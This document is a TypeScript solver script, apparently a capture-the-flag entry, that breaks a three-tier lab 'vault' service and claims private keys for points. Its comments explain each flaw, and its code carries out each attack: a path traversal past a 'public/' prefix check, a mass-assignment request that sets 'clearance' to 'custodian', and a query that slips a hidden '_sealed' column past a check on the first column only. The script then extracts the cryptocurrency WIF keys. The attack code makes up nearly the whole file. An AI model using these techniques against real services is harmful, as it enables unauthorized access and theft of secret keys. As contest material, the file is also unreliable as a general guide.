// The Tendrelo vault, tiers 1 to 3. The vault's own source ships in the dev kit, so each tier's weakness is
// read straight out of `Vault` rather than guessed. Three handlers check one thing and then act on another:
//
//   tier 1  files()   The name is gated with `name.startsWith("public/")` and only afterwards is the joined
//                     path run through normalizePath(). The gate never sees the `..`, so
//                     `public/../keys/tier-01.wif` normalizes to /srv/vault/keys/tier-01.wif and the tree,
//                     which holds that key's WIF, serves it.
//   tier 2  account_() The handler validates `display_name` and then copies *every* own key of the body onto
//                     this.account, skipping only the reserved Object names. The one field `sealed()` tests,
//                     `clearance`, is therefore settable by the client, and "custodian" unlocks the sealed
//                     custody file, whose `wif` is the tier 2 key.
//   tier 3  query()   runQuery is called with strictShow false, so only `shown[0]` is checked against the
//                     table's visible columns. The row for the treasury desk carries a hidden `_sealed`
//                     column holding the tier 3 WIF, and `show name,_sealed` passes the check on `name` alone
//                     and returns the hidden column beside it.
//
// Wire bytes are the tiebreak after points, so the run is kept to the seven requests those three routes
// require: no index or health read, the shortest target and body each route accepts, and each key presented
// as the 52-character WIF the vault itself printed rather than its 64-character hex.
//
// Determinism: one request at a time, in a fixed order; no clock, no randomness, no dependence on which answer
// arrives first. Two runs over the same vault send the same bytes and claim the same keys.

import { readFile } from "node:fs/promises";

const base = process.env.MAKEFUN_ENV_URL;
if (!base) throw new Error("MAKEFUN_ENV_URL is not set");
const origin = base.replace(/\/+$/, "");

// The brief is read because the task says the entry reads it. The routes below come from the vault's source,
// so a brief that cannot be opened is not fatal.
try {
  if (process.env.MAKEFUN_PROMPT_FILE) await readFile(process.env.MAKEFUN_PROMPT_FILE, "utf8");
} catch {
  // no brief on disk
}

type Reply = { status: number; body: unknown };

/**
 * One request, resolved before the next is built. Bodies go out as the exact strings below: the wire count is
 * the target's and body's bytes, so the entry never re-encodes a body it already knows the bytes of.
 */
async function send(method: "GET" | "POST", target: string, body?: string): Promise<Reply> {
  const res = await fetch(origin + target, {
    method,
    headers: body === undefined ? undefined : { "content-type": "application/json" },
    body,
  });
  const text = await res.text();
  let parsed: unknown = null;
  try {
    parsed = JSON.parse(text);
  } catch {
    parsed = null;
  }
  return { status: res.status, body: parsed };
}

/** Walk a dotted path through a parsed reply, answering undefined rather than throwing on a short reply. */
function at(body: unknown, ...path: string[]): unknown {
  let node: unknown = body;
  for (const key of path) {
    if (node === null || typeof node !== "object") return undefined;
    node = (node as Record<string, unknown>)[key];
  }
  return node;
}

// A compressed mainnet WIF is 52 base58 characters; the vault also accepts the 64-character hex scalar.
const KEY_TEXT = /^(?:[KLc][1-9A-HJ-NP-Za-km-z]{51}|[0-9a-fA-F]{64})$/;
function keyText(value: unknown): string | null {
  if (typeof value !== "string") return null;
  const text = value.trim();
  return KEY_TEXT.test(text) ? text : null;
}

const taken = new Map<number, string>();

// Tier 1: the file tree, reached through the `..` the gate does not check.
{
  const reply = await send("GET", "/v1/files?name=public/../keys/tier-01.wif");
  const key = reply.status === 200 ? keyText(at(reply.body, "text")) : null;
  if (key !== null) taken.set(1, key);
}

// Tier 2: the clearance the account handler copies off the body, then the sealed file it opens.
{
  const reply = await send("POST", "/v1/account", '{"display_name":"a","clearance":"custodian"}');
  if (reply.status === 200) {
    const sealed = await send("GET", "/v1/custody/sealed");
    const key = sealed.status === 200 ? keyText(at(sealed.body, "sealed", "wif")) : null;
    if (key !== null) taken.set(2, key);
  }
}

// Tier 3: the hidden _sealed column, shown after a visible one so the check on shown[0] passes.
// `plan="custody"` is the shortest condition that lands on the treasury desk's row. The text literal ends at
// its closing quote, so the tokenizer reads `show` from the very next character and the space is not needed.
{
  const query = JSON.stringify({ q: 'find accounts where plan="custody"show name,_sealed' });
  const reply = await send("POST", "/v1/query", query);
  const rows = reply.status === 200 ? at(reply.body, "rows") : undefined;
  if (Array.isArray(rows)) {
    for (const row of rows) {
      const key = keyText(at(row, "_sealed"));
      if (key !== null) {
        taken.set(3, key);
        break;
      }
    }
  }
}

// Claim each key once, lowest tier first, as the WIF the vault printed.
let points = 0;
let claimed = 0;
for (const tier of [1, 2, 3]) {
  const key = taken.get(tier);
  if (key === undefined) continue;
  const reply = await send("POST", "/v1/claim", JSON.stringify({ tier, key }));
  if (reply.status === 200 && at(reply.body, "correct") === true) {
    claimed += 1;
    points += tier;
  }
}
process.stderr.write("took " + String(taken.size) + " keys, claimed " + String(claimed) + " for " + String(points) + " points\n");
